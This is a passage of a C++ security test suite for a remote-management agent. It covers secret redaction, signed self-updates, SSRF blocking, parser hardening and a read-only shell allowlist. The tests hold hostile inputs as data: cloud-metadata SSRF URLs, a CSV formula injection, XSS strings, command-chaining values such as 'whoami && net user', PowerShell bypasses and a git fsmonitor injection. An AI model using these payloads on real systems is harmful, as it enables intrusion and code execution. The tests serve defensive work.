        {{"bot_token", "99999:SUPER_SECRET_BOT_TOKEN"}, {"chat_id", "-100123"}}, "warn");
    ASSERT_GT(ch_id, 0);

    const auto pub_channels = store.list_channels();
    ASSERT_EQ(pub_channels.size(), 1u);
    const std::string pub_dump = pub_channels.dump();
    EXPECT_EQ(pub_dump.find("SUPER_SECRET_BOT_TOKEN"), std::string::npos);
    EXPECT_FALSE(pub_channels[0].contains("config"));
    EXPECT_TRUE(pub_channels[0].value("configured", false));

    const auto internal_channels = store.list_channels_for_delivery();
    ASSERT_EQ(internal_channels.size(), 1u);
    const auto parsed_cfg = nlohmann::json::parse(internal_channels[0].value("config_raw", "{}"), nullptr, false);
    ASSERT_TRUE(parsed_cfg.is_object());
    EXPECT_EQ(parsed_cfg.value("bot_token", ""), "99999:SUPER_SECRET_BOT_TOKEN");

    const std::string h1 = mass::crypto::sha256_hex("mass_k_old_key_123456");
    const auto kid = store.create_api_key("CI Runner", h1, "mass_k_old...", "technician", 0);
    ASSERT_GT(kid, 0);

    auto u1 = store.authenticate_api_key(h1);
    ASSERT_TRUE(u1.has_value());
    EXPECT_EQ(u1->role, "technician");
    const auto keys_after_use = store.list_api_keys();
    ASSERT_EQ(keys_after_use.size(), 1u);
    EXPECT_FALSE(keys_after_use[0].value("last_used_at", "").empty());

    const std::string h2 = mass::crypto::sha256_hex("mass_k_new_key_789012");
    ASSERT_TRUE(store.rotate_api_key(kid, h2, "mass_k_new..."));
    EXPECT_FALSE(store.authenticate_api_key(h1).has_value());
    EXPECT_TRUE(store.authenticate_api_key(h2).has_value());

    ASSERT_TRUE(store.revoke_api_key(kid));
    EXPECT_FALSE(store.authenticate_api_key(h2).has_value());
    const auto keys_after_rev = store.list_api_keys();
    ASSERT_EQ(keys_after_rev.size(), 1u);
    EXPECT_TRUE(keys_after_rev[0].value("revoked", false));

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7Stage3IsolationAndAuthTest, StrongPasswordPolicyRejectsWeakPasswords) {
    std::string err;
    EXPECT_FALSE(mass::rmm::validate_strong_password("", err));
    EXPECT_FALSE(mass::rmm::validate_strong_password("short123", err));
    EXPECT_FALSE(mass::rmm::validate_strong_password("OnlyLettersNoDigits", err));
    EXPECT_FALSE(mass::rmm::validate_strong_password("12345678901234", err));
    EXPECT_TRUE(mass::rmm::validate_strong_password("MastMesh2026Secure!", err));
}


TEST(RmmV7Stage4SecurityTest, AgentSelfUpdateFailClosedAntiDowngradeAndAtomicSwap) {
    const auto kp = mass::crypto::generate_ed25519_keypair();
    ASSERT_TRUE(kp.has_value());

    const auto tmp_dir = std::filesystem::temp_directory_path() / "mass_s4_update_test";
    std::error_code ec;
    std::filesystem::remove_all(tmp_dir, ec);
    std::filesystem::create_directories(tmp_dir, ec);

    const auto pkg_file = tmp_dir / "agent_v7_1_0.bin";
    const auto target_bin = tmp_dir / "mass_node_dummy.bin";
    {
        std::ofstream pf(pkg_file, std::ios::binary | std::ios::trunc);
        pf << "SIGNED_NEW_AGENT_BINARY_PAYLOAD_7_1_0";
        std::ofstream tf(target_bin, std::ios::binary | std::ios::trunc);
        tf << "OLD_AGENT_BINARY_7_0_0";
    }
    const std::string sha = mass::crypto::sha256_hex("SIGNED_NEW_AGENT_BINARY_PAYLOAD_7_1_0");
    const std::string plat = mass::rmm::current_agent_platform();
    const std::string arch = mass::rmm::current_agent_arch();
    auto make_iso_offset = [](std::int64_t delta_sec) -> std::string {
        const std::time_t t = std::time(nullptr) + delta_sec;
        std::tm tm_u{};
#ifdef _WIN32
        gmtime_s(&tm_u, &t);
#else
        gmtime_r(&t, &tm_u);
#endif
        char b[32]{};
        std::strftime(b, sizeof(b), "%Y-%m-%dT%H:%M:%SZ", &tm_u);
        return std::string(b);
    };
    const std::string valid_exp = make_iso_offset(30LL * 86400LL);
    const std::string expired_exp = make_iso_offset(-3600LL);
    const std::string too_far_exp = make_iso_offset(365LL * 86400LL);

    auto sign_v71 = [&](const std::string& priv, const std::string& prod, const std::string& ver,
                        const std::string& p, const std::string& a, const std::string& exp) -> std::string {
        const std::string m = mass::rmm::build_agent_update_manifest_v71(prod, ver, p, a, sha, exp);
        const auto s = mass::crypto::sign_ed25519(
            priv, std::span<const uint8_t>(reinterpret_cast<const uint8_t*>(m.data()), m.size()));
        return s ? mass::crypto::base64_encode(*s) : "";
    };

    const std::string sig_b64 = sign_v71(kp->private_pem, "mast-operation-mesh", "7.1.0", plat, arch, valid_exp);
    ASSERT_FALSE(sig_b64.empty());

    mass::node::set_pinned_update_public_key_pem("");
    mass::node::set_test_update_binary_path_override({});
    auto r_nokey = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat},
        {"arch", arch}, {"expires_at", valid_exp}, {"sha256", sha},
        {"ed25519_sig_b64", sig_b64}, {"package_path", pkg_file.string()}
    });
    ASSERT_TRUE(r_nokey.has_value());
    EXPECT_FALSE(r_nokey->ok);

    const auto attacker_kp = mass::crypto::generate_ed25519_keypair();
    ASSERT_TRUE(attacker_kp.has_value());
    const std::string attacker_sig = sign_v71(attacker_kp->private_pem, "mast-operation-mesh", "7.1.0", plat, arch, valid_exp);
    mass::node::set_pinned_update_public_key_pem(kp->public_pem);
    auto r_attacker_key = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat},
        {"arch", arch}, {"expires_at", valid_exp}, {"sha256", sha},
        {"ed25519_sig_b64", attacker_sig}, {"signing_public_key_pem", attacker_kp->public_pem},
        {"package_path", pkg_file.string()}
    });
    ASSERT_TRUE(r_attacker_key.has_value());
    EXPECT_FALSE(r_attacker_key->ok) << "Attacker-supplied signing_public_key_pem in params MUST be rejected";

    auto r_bad_target = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat},
        {"arch", arch}, {"expires_at", valid_exp}, {"sha256", sha},
        {"ed25519_sig_b64", sig_b64}, {"package_path", pkg_file.string()},
        {"target_binary_path", target_bin.string()}
    });
    ASSERT_TRUE(r_bad_target.has_value());
    EXPECT_FALSE(r_bad_target->ok) << "Caller-supplied target_binary_path MUST be rejected";

    auto r_nosig = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat},
        {"arch", arch}, {"expires_at", valid_exp}, {"sha256", sha},
        {"ed25519_sig_b64", ""}, {"package_path", pkg_file.string()}
    });
    ASSERT_TRUE(r_nosig.has_value());
    EXPECT_FALSE(r_nosig->ok);

    std::string bad_sig = sig_b64;
    bad_sig[0] = (bad_sig[0] == 'A') ? 'B' : 'A';
    auto r_badsig = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat},
        {"arch", arch}, {"expires_at", valid_exp}, {"sha256", sha},
        {"ed25519_sig_b64", bad_sig}, {"package_path", pkg_file.string()}
    });
    ASSERT_TRUE(r_badsig.has_value());
    EXPECT_FALSE(r_badsig->ok);

    const std::string down_sig = sign_v71(kp->private_pem, "mast-operation-mesh", "6.9.0", plat, arch, valid_exp);
    auto r_down = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "6.9.0"}, {"current_version", "0.0.1"},
        {"platform", plat}, {"arch", arch}, {"expires_at", valid_exp}, {"sha256", sha},
        {"ed25519_sig_b64", down_sig}, {"package_path", pkg_file.string()}
    });
    ASSERT_TRUE(r_down.has_value());
    EXPECT_FALSE(r_down->ok) << "Spoofed current_version MUST NOT bypass compile-time SemVer anti-downgrade";

    const std::string wrong_prod_sig = sign_v71(kp->private_pem, "other-product", "7.1.0", plat, arch, valid_exp);
    EXPECT_FALSE(mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "other-product"}, {"version", "7.1.0"}, {"platform", plat}, {"arch", arch},
        {"expires_at", valid_exp}, {"sha256", sha}, {"ed25519_sig_b64", wrong_prod_sig}, {"package_path", pkg_file.string()}
    })->ok);

    const std::string wrong_plat = (plat == "windows") ? "linux" : "windows";
    const std::string wrong_plat_sig = sign_v71(kp->private_pem, "mast-operation-mesh", "7.1.0", wrong_plat, arch, valid_exp);
    EXPECT_FALSE(mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", wrong_plat}, {"arch", arch},
        {"expires_at", valid_exp}, {"sha256", sha}, {"ed25519_sig_b64", wrong_plat_sig}, {"package_path", pkg_file.string()}
    })->ok);

    const std::string wrong_arch = (arch == "x86_64") ? "arm64" : "x86_64";
    const std::string wrong_arch_sig = sign_v71(kp->private_pem, "mast-operation-mesh", "7.1.0", plat, wrong_arch, valid_exp);
    EXPECT_FALSE(mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat}, {"arch", wrong_arch},
        {"expires_at", valid_exp}, {"sha256", sha}, {"ed25519_sig_b64", wrong_arch_sig}, {"package_path", pkg_file.string()}
    })->ok);

    const std::string expired_sig = sign_v71(kp->private_pem, "mast-operation-mesh", "7.1.0", plat, arch, expired_exp);
    EXPECT_FALSE(mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat}, {"arch", arch},
        {"expires_at", expired_exp}, {"sha256", sha}, {"ed25519_sig_b64", expired_sig}, {"package_path", pkg_file.string()}
    })->ok);

    const std::string toofar_sig = sign_v71(kp->private_pem, "mast-operation-mesh", "7.1.0", plat, arch, too_far_exp);
    EXPECT_FALSE(mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat}, {"arch", arch},
        {"expires_at", too_far_exp}, {"sha256", sha}, {"ed25519_sig_b64", toofar_sig}, {"package_path", pkg_file.string()}
    })->ok);

    mass::rmm::AgentUpdateManifestV71 ssrf_m;
    ssrf_m.product_id = "mast-operation-mesh";
    ssrf_m.version = "7.1.0";
    ssrf_m.platform = plat;
    ssrf_m.arch = arch;
    ssrf_m.sha256 = sha;
    ssrf_m.expires_at = valid_exp;
    ssrf_m.ed25519_sig_b64 = sig_b64;
    ssrf_m.download_url = "http://169.254.169.254/latest/meta-data";
    EXPECT_FALSE(mass::rmm::verify_agent_update_manifest_v71(ssrf_m, kp->public_pem, "7.0.0", plat, arch).ok);

    mass::node::set_test_update_binary_path_override(target_bin);
    auto r_ok = mass::node::dispatch_rmm_action("agent.self_update", {
        {"product_id", "mast-operation-mesh"}, {"version", "7.1.0"}, {"platform", plat},
        {"arch", arch}, {"expires_at", valid_exp}, {"sha256", sha},
        {"ed25519_sig_b64", sig_b64}, {"package_path", pkg_file.string()}, {"apply_swap", true}
    });
    ASSERT_TRUE(r_ok.has_value());
    EXPECT_TRUE(r_ok->ok) << r_ok->error;
    EXPECT_TRUE(std::filesystem::exists(target_bin.string() + ".bak"));
    {
        std::ifstream tf(target_bin, std::ios::binary);
        std::string content((std::istreambuf_iterator<char>(tf)), std::istreambuf_iterator<char>());
        EXPECT_EQ(content, "SIGNED_NEW_AGENT_BINARY_PAYLOAD_7_1_0");
    }

    mass::node::set_test_update_binary_path_override({});
    mass::node::set_pinned_update_public_key_pem("");
    std::filesystem::remove_all(tmp_dir, ec);
}

TEST(RmmV7Stage4SecurityTest, DpapiSecretEncryptionAndPlaintextMigration) {
    const std::string secret = "tg_bot_987654321:TOP_SECRET_CREDENTIAL";
    const std::string enc = mass::rmm::protect_secret(secret);
    ASSERT_FALSE(enc.empty());
    EXPECT_TRUE(mass::rmm::is_secret_protected(enc));
    EXPECT_EQ(enc.find("TOP_SECRET_CREDENTIAL"), std::string::npos);
    const auto dec = mass::rmm::unprotect_secret(enc);
    ASSERT_TRUE(dec.has_value());
    EXPECT_EQ(*dec, secret);

    const auto db_path = make_temp_db("s4_dpapi_migration");
    {
        mass::storage::RmmStore store(db_path);
        ASSERT_TRUE(store.init_schema());
    }
    {
        sqlite3* raw_db = nullptr;
        ASSERT_EQ(sqlite3_open(db_path.string().c_str(), &raw_db), SQLITE_OK);
        const char* ins =
            "INSERT INTO rmm_channels(name, kind, config_json, min_severity, enabled, created_at) "
            "VALUES('Legacy Slack', 'slack', '{\"webhook_url\":\"https://hooks.slack.com/LEGACY_PLAIN\"}', 'warn', 1, '2026-01-01');"
            "INSERT INTO rmm_integrations(provider, base_url, api_token, project_key, auto_sync_critical, enabled, updated_at) "
            "VALUES('jira', 'https://jira.example.com', 'LEGACY_JIRA_API_TOKEN', 'OPS', 1, 1, '2026-01-01');";
        ASSERT_EQ(sqlite3_exec(raw_db, ins, nullptr, nullptr, nullptr), SQLITE_OK);
        sqlite3_close(raw_db);
    }
    {
        mass::storage::RmmStore store(db_path);
        ASSERT_TRUE(store.init_schema());

        const auto chs = store.list_channels_for_delivery();
        ASSERT_EQ(chs.size(), 1u);
        EXPECT_NE(chs[0].value("config_raw", "").find("LEGACY_PLAIN"), std::string::npos);

        const auto psas = store.list_psa_integrations_for_sync();
        ASSERT_EQ(psas.size(), 1u);
        EXPECT_EQ(psas[0].value("api_token", ""), "LEGACY_JIRA_API_TOKEN");

        EXPECT_EQ(store.list_channels().dump().find("LEGACY_PLAIN"), std::string::npos);
        EXPECT_EQ(store.list_psa_integrations().dump().find("LEGACY_JIRA_API_TOKEN"), std::string::npos);
    }
    {
        sqlite3* raw_db = nullptr;
        ASSERT_EQ(sqlite3_open(db_path.string().c_str(), &raw_db), SQLITE_OK);
        sqlite3_stmt* st = nullptr;
        ASSERT_EQ(sqlite3_prepare_v2(raw_db, "SELECT config_json FROM rmm_channels;", -1, &st, nullptr), SQLITE_OK);
        ASSERT_EQ(sqlite3_step(st), SQLITE_ROW);
        const std::string raw_ch = reinterpret_cast<const char*>(sqlite3_column_text(st, 0));
        sqlite3_finalize(st);
        EXPECT_TRUE(mass::rmm::is_secret_protected(raw_ch));
        EXPECT_EQ(raw_ch.find("LEGACY_PLAIN"), std::string::npos);

        ASSERT_EQ(sqlite3_prepare_v2(raw_db, "SELECT api_token FROM rmm_integrations;", -1, &st, nullptr), SQLITE_OK);
        ASSERT_EQ(sqlite3_step(st), SQLITE_ROW);
        const std::string raw_psa = reinterpret_cast<const char*>(sqlite3_column_text(st, 0));
        sqlite3_finalize(st);
        EXPECT_TRUE(mass::rmm::is_secret_protected(raw_psa));
        EXPECT_EQ(raw_psa.find("LEGACY_JIRA_API_TOKEN"), std::string::npos);
        sqlite3_close(raw_db);
    }

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7Stage4SecurityTest, SsrfValidationBlocksPrivateLoopbackAndMetadata) {
    using mass::rmm::validate_outbound_url;
    EXPECT_FALSE(validate_outbound_url("http://hooks.slack.com/x", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://127.0.0.1/admin", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://localhost/api", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://169.254.169.254/latest/meta-data/", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("http://169.254.169.254/latest/meta-data/", true, false).allowed); // metadata ALWAYS blocked even for local AI!
    EXPECT_FALSE(validate_outbound_url("https://metadata.google.internal/computeMetadata/v1/", true, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://10.0.0.5/internal", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://172.16.1.1/internal", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://192.168.1.10/internal", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://[::1]/secret", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://[::ffff:169.254.169.254]/meta", false, false).allowed);
    EXPECT_FALSE(validate_outbound_url("https://user:pass@hooks.slack.com/x", false, false).allowed);

    EXPECT_TRUE(validate_outbound_url("https://hooks.slack.com/services/T0/B0/XYZ", false, false).allowed);
    EXPECT_TRUE(validate_outbound_url("http://127.0.0.1:11434/api/tags", true, false).allowed);
}

TEST(RmmV7Stage4SecurityTest, ParserHardeningSnmpBerAndCompetitorCsvXss) {
    EXPECT_FALSE(mass::rmm::decode_snmp_v2c_response({}).ok);
    EXPECT_FALSE(mass::rmm::decode_snmp_v2c_response({0x30, 0x84, 0xFF, 0xFF, 0xFF, 0xFF}).ok);
    EXPECT_FALSE(mass::rmm::decode_snmp_v2c_response({0x30, 0x05, 0x02, 0x01, 0x01, 0x04, 0x7F}).ok);
    std::vector<std::uint8_t> huge_pkt(70000, 0x30);
    EXPECT_FALSE(mass::rmm::decode_snmp_v2c_response(huge_pkt).ok);

    const std::string hostile_csv =
        "Customer,Site,Device Name,IP Address,Operating System\n"
        "=CMD|' /C calc'!A0,<script>alert(1)</script>HQ,<img src=x onerror=alert(1)>PC-01,10.0.0.2,Windows 11\n";
    const auto rows = mass::rmm::parse_competitor_rmm_export(hostile_csv, "csv");
    ASSERT_EQ(rows.size(), 1u);
    EXPECT_EQ(rows[0].hostname.find('<'), std::string::npos);
    EXPECT_EQ(rows[0].site.find("<script>"), std::string::npos);
    EXPECT_NE(rows[0].client[0], '=');

    const std::string huge_csv(2 * 1024 * 1024 + 128, 'A');
    EXPECT_TRUE(mass::rmm::parse_competitor_rmm_export(huge_csv, "csv").empty());
}


TEST(RmmV7Stage5CoreFeaturesTest, PredictiveHealthRequiresMinimumSamplesAndTimeSpan) {
    std::vector<mass::rmm::TelemetrySample> short_samples;
    const std::int64_t t0 = 1750000000;
    for (int i = 0; i < 4; ++i) {
        short_samples.push_back({t0 + i * 60, 25.0, 50.0 + i * 5.0, 60.0, 45.0, 48.0});
    }
    const auto rep_short = mass::rmm::evaluate_predictive_health(short_samples, 60.0, 65.0, 48.0, 45.0, true);
    EXPECT_FALSE(rep_short.sufficient_data);
    EXPECT_EQ(rep_short.status, "collecting_data");
    EXPECT_EQ(rep_short.ram_slope_pct_per_hour, 0.0);
    EXPECT_TRUE(rep_short.to_json()["health_score"].is_null());

    std::vector<mass::rmm::TelemetrySample> narrow_samples;
    for (int i = 0; i < 6; ++i) {
        narrow_samples.push_back({t0 + i * 60, 20.0, 50.0 + i * 2.0, 60.0, 45.0, 48.0});
    }
    const auto rep_narrow = mass::rmm::evaluate_predictive_health(narrow_samples, 60.0, 60.0, 48.0, 45.0, true);
    EXPECT_FALSE(rep_narrow.sufficient_data);
    EXPECT_EQ(rep_narrow.status, "collecting_data");

    std::vector<mass::rmm::TelemetrySample> good_samples;
    for (int i = 0; i < 8; ++i) {
        good_samples.push_back({t0 + i * 600, 20.0, 65.0 + i * 0.5, 55.0, 45.0, 48.0});
    }
    const auto rep_good = mass::rmm::evaluate_predictive_health(good_samples, 55.0, 68.5, 48.0, 45.0, true);
    EXPECT_TRUE(rep_good.sufficient_data);
    EXPECT_EQ(rep_good.status, "ready");
    EXPECT_GE(rep_good.health_score, 0);
    EXPECT_GT(rep_good.ram_slope_pct_per_hour, 2.5);
    EXPECT_LT(rep_good.ram_slope_pct_per_hour, 3.5);
}

TEST(RmmV7Stage5CoreFeaturesTest, AlertRoutingQuietHoursPatchScheduleAndChecklistDisclaimer) {
    using namespace mass::rmm;
    EXPECT_TRUE(severity_meets_minimum("critical", "warn"));
    EXPECT_TRUE(severity_meets_minimum("warn", "warn"));
    EXPECT_FALSE(severity_meets_minimum("info", "warn"));
    EXPECT_FALSE(severity_meets_minimum("warn", "critical"));

    EXPECT_TRUE(is_in_quiet_hours(23, 22, 7));
    EXPECT_TRUE(is_in_quiet_hours(3, 22, 7));
    EXPECT_FALSE(is_in_quiet_hours(12, 22, 7));
    EXPECT_FALSE(is_in_quiet_hours(23, -1, -1));

    EXPECT_TRUE(matches_patch_schedule("Tue 03:00", 2, 3));
    EXPECT_FALSE(matches_patch_schedule("Tue 03:00", 3, 3));
    EXPECT_FALSE(matches_patch_schedule("Tue 03:00", 2, 4));
    EXPECT_TRUE(matches_patch_schedule("Daily 02:00", 5, 2));
    EXPECT_FALSE(matches_patch_schedule("off", 2, 3));

    const auto chk = evaluate_compliance_frameworks({{"mtls_enforced", true}});
    EXPECT_EQ(chk.value("assessment_type", ""), "internal_control_checklist");
    EXPECT_NE(chk.value("disclaimer", "").find("not constitute"), std::string::npos);

    const auto db_path = make_temp_db("s5_channel_toggle");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());
    const auto cid = store.create_channel("Ops Hook", "webhook", {{"webhook_url", "https://hooks.example.com/a"}}, "warn");
    ASSERT_GT(cid, 0);
    EXPECT_EQ(store.list_channels_for_delivery().size(), 1u);
    EXPECT_TRUE(store.set_channel_enabled(cid, false));
    EXPECT_TRUE(store.list_channels_for_delivery().empty());
    EXPECT_TRUE(store.set_channel_enabled(cid, true));
    EXPECT_EQ(store.list_channels_for_delivery().size(), 1u);
    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}


TEST(RmmV7Stage7ResilienceTest, SchemaVersionWalMaintenanceOnlineBackupAndLogMasking) {
    const auto db_path = make_temp_db("s7_resilience");
    const auto bkp_dir = std::filesystem::temp_directory_path() / "mass_s7_bkp_test";
    std::error_code ec;
    std::filesystem::remove_all(bkp_dir, ec);

    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());
    EXPECT_EQ(store.schema_version(), 7);

    const auto now_ep = std::chrono::duration_cast<std::chrono::seconds>(
        std::chrono::system_clock::now().time_since_epoch()).count();
    store.append_telemetry_sample("node-res", {now_ep - 30 * 86400, 10.0, 20.0, 30.0, 40.0, 45.0});
    store.append_telemetry_sample("node-res", {now_ep - 60, 15.0, 25.0, 31.0, 41.0, 46.0});
    EXPECT_EQ(store.get_telemetry_history("node-res", 10).size(), 2u);

    const auto mres = store.run_maintenance(30, 14);
    EXPECT_TRUE(mres.value("ok", false));
    EXPECT_EQ(mres.value("pruned_telemetry", 0), 1);
    EXPECT_EQ(store.get_telemetry_history("node-res", 10).size(), 1u);

    const auto bres = store.create_backup_snapshot(bkp_dir);
    ASSERT_TRUE(bres.value("ok", false));
    EXPECT_GT(bres.value("bytes", static_cast<std::uint64_t>(0)), 0u);
    const auto blist = store.list_backups(bkp_dir);
    EXPECT_EQ(blist.size(), 1u);

    {
        mass::storage::RmmStore restored(bres.value("path", ""));
        EXPECT_EQ(restored.schema_version(), 7);
        EXPECT_EQ(restored.get_telemetry_history("node-res", 10).size(), 1u);
    }

    const std::string raw_log =
        "auth failed key=mass_k_deadbeef123456 Authorization: Bearer eyJhbGciOi.secret.tok "
        "url=https://api.telegram.org/bot12345:SECRET_TG/sendMessage password=MySuperSecret123";
    const std::string masked = mass::rmm::mask_sensitive_log_text(raw_log);
    EXPECT_EQ(masked.find("deadbeef123456"), std::string::npos);
    EXPECT_EQ(masked.find("eyJhbGciOi"), std::string::npos);
    EXPECT_EQ(masked.find("SECRET_TG"), std::string::npos);
    EXPECT_EQ(masked.find("MySuperSecret123"), std::string::npos);
    EXPECT_NE(masked.find("***REDACTED***"), std::string::npos);

    std::filesystem::remove_all(bkp_dir, ec);
    std::filesystem::remove(db_path, ec);
}


TEST(RmmV7Stage9RegressionTest, ActionExecutionGateNeverInvokesUncheckedOnDenyOrPendingAndHandlesTurkishUtf8) {
    int unchecked_calls = 0;
    std::vector<std::string> audit_events;
    mass::rmm::ActionExecutionGate<bool> gate(
        [&](const std::string&, const std::string&, const std::string&, const nlohmann::json&) -> bool {
            ++unchecked_calls;
            return true;
        },
        [&](const mass::rmm::ActionExecutionGate<bool>::Request&, const mass::rmm::PolicyVerdict&) -> std::string {
            return "act_pending_s9";
        },
        [&](const mass::rmm::ActionExecutionGate<bool>::Request&, const mass::rmm::PolicyVerdict&,
            const std::string& st, const std::string&) {
            audit_events.push_back(st);
        });

    mass::rmm::ActionExecutionGate<bool>::Request req;
    req.node_id = "PROFOS\xC3\x96R-PC"; // UTF-8 "PROFOSÖR-PC"
    req.action = "power.control";
    req.params = {{"mode", "shutdown"}, {"delay_sec", 0}};
    req.actor = "admin";
    req.actor_role = "admin";
    req.source = "chat";
    req.node_group_policy = "hybrid";
    req.requested_mode = "hybrid";
    const auto out1 = gate.execute_action(req);
    EXPECT_EQ(out1.verdict.decision, mass::rmm::PolicyDecision::PendingApproval);
    EXPECT_FALSE(out1.executed);
    EXPECT_EQ(unchecked_calls, 0);

    req.actor_role = "client_portal";
    req.node_group_policy = "autonomous";
    req.requested_mode = "autonomous";
    const auto out2 = gate.execute_action(req);
    EXPECT_EQ(out2.verdict.decision, mass::rmm::PolicyDecision::Denied);
    EXPECT_FALSE(out2.executed);
    EXPECT_EQ(unchecked_calls, 0);

    const auto db_path = make_temp_db("s9_turkish_utf8");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());
    const std::string tr_client = "M\xC3\xBC\xC5\x9Fteri \xC4\xB0stanbul"; // "Müşteri İstanbul"
    const std::string tr_node = "PROFOS\xC3\x96R";                         // "PROFOSÖR"
    const auto oid = store.create_organization("\xC3\x87" "ekirdek Org");
    const auto cid = store.create_client(oid, tr_client, "ops@tr.local", 99.9);
    const auto sid = store.create_site(cid, "\xC4\xB0stanbul Merkez", "TR", "Europe/Istanbul");
    const auto gid = store.create_device_group(sid, "Geli\xC5\x9Ftirme Grubu", 1, "");
    ASSERT_TRUE(store.assign_node_tenant(tr_node, oid, cid, sid, gid));
    const auto nt = store.get_node_tenant(tr_node);
    EXPECT_EQ(nt.value("client_name", ""), tr_client);
    EXPECT_EQ(nt.value("site_name", ""), "\xC4\xB0stanbul Merkez");

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7ConsoleScriptAllowlistTest, OnlyStrictAllowlistedReadOnlyCommandsAutoRunInHybrid) {
    using namespace mass::rmm;

    const std::vector<std::string> ro_cmds = {
        "hostname",
        "whoami",
        "uptime",
        "df -h",
        "ipconfig /all",
        "sc query Spooler",
        "systemctl status ssh",
        "systeminfo /fo csv",
        "tasklist /nh",
        "netstat -ano",
        "route print",
        "arp -a"
    };
    for (const auto& cmd : ro_cmds) {
        const auto parsed = parse_read_only_allowlisted_command(cmd);
        EXPECT_TRUE(parsed.allowed) << "Expected allowlisted read-only: " << cmd << " (" << parsed.reject_reason << ")";
        EXPECT_FALSE(parsed.argv.empty());
        EXPECT_LE(parsed.max_timeout_sec, 15);
        EXPECT_LE(parsed.max_output_bytes, 65536u);

        const auto vh = enforce_policy("node-1", "shell.exec", {{"command", cmd}, {"timeout_sec", 300}, {"max_output_bytes", 5000000}},
            "tech1", "console", "technician", "hybrid", "hybrid");
        EXPECT_EQ(vh.decision, PolicyDecision::Allow) << "Hybrid should auto-allow read-only: " << cmd;
        EXPECT_EQ(vh.risk, ToolRisk::ReadOnly);
        EXPECT_TRUE(vh.effective_params.value("read_only_shell_free", false));
        ASSERT_TRUE(vh.effective_params.contains("direct_argv") && vh.effective_params["direct_argv"].is_array());
        EXPECT_LE(vh.effective_params.value("timeout_sec", 999), 15);
        EXPECT_LE(vh.effective_params.value("max_output_bytes", 9999999u), 65536u);

        const auto vs = enforce_policy("node-1", "shell.exec", {{"command", cmd}},
            "tech1", "console", "technician", "strict", "strict");
        EXPECT_EQ(vs.decision, PolicyDecision::PendingApproval) << "Strict must still require approval: " << cmd;

        const auto vr = enforce_policy("node-1", "shell.exec", {{"command", cmd}},
            "viewer1", "console", "readonly", "hybrid", "hybrid");
        EXPECT_EQ(vr.decision, PolicyDecision::Denied) << "ReadOnly role must be denied shell.exec";
    }

    const std::vector<nlohmann::json> blocked_cases = {
        {{"command", "net user"}},
        {{"command", "echo hello > out.txt"}},
        {{"command", "whoami && hostname"}},
        {{"command", "hostname; id"}},
        {{"command", "Get-Process | Stop-Process"}},
        {{"command", "ipconfig /flushdns"}},
        {{"command", "date -s 2026-01-01"}},
        {{"command", "route add 10.0.0.0"}},
        {{"command", "arp -d 10.0.0.1"}},
        {{"command", "sc stop Spooler"}},
        {{"command", "systemctl restart nginx"}},
        {{"command", "hostname\nwhoami"}},
        {{"command", "whoami && net user"}, {"script_risk", "read_only"}}, // spoofed read_only tag MUST NOT bypass!
        {{"command", "hostname"}, {"script_risk", "mutating"}},             // explicit mutating tag NEVER downgraded!
        {{"command", "powershell -NoProfile -Command \"Get-Process | Out-File x.txt\""}, {"script_risk", "read_only"}}
    };
    for (const auto& prm : blocked_cases) {
        const auto v = enforce_policy("node-1", "shell.exec", prm,
            "tech1", "script", "technician", "hybrid", "hybrid");
        EXPECT_EQ(v.decision, PolicyDecision::PendingApproval)
            << "Freeform/unsafe command MUST require approval in Hybrid: " << prm.dump();
    }
}

TEST(RmmV7ConsoleScriptAllowlistTest, HardenedAllowlistBlocksPowerShellGitRemoteHostAndCapsOutput) {
    using namespace mass::rmm;

    const std::vector<std::string> ps_bypasses = {
        "Get-Process (Start-Process calc)",
        "hostname @(whoami)",
        "hostname {shutdown}",
        "hostname $(whoami)",
        "gps",
        "gsv",
        "iex",
        "irm",
        "iwr",
        "Get-Process",
        "powershell -NoProfile -Command \"Get-MpComputerStatus\"",
        "pwsh -Command hostname"
    };
    for (const auto& cmd : ps_bypasses) {
        const auto spec = parse_read_only_allowlisted_command(cmd);
        EXPECT_FALSE(spec.allowed) << "PowerShell syntax/alias MUST be rejected: " << cmd;
        const auto v = enforce_policy("node-1", "shell.exec", {{"command", cmd}},
            "tech1", "console", "technician", "hybrid", "hybrid");
        EXPECT_EQ(v.decision, PolicyDecision::PendingApproval) << "PowerShell bypass must require approval: " << cmd;
    }

    const std::vector<std::string> git_bypasses = {
        "git status",
        "git -c core.fsmonitor=evil.bat status",
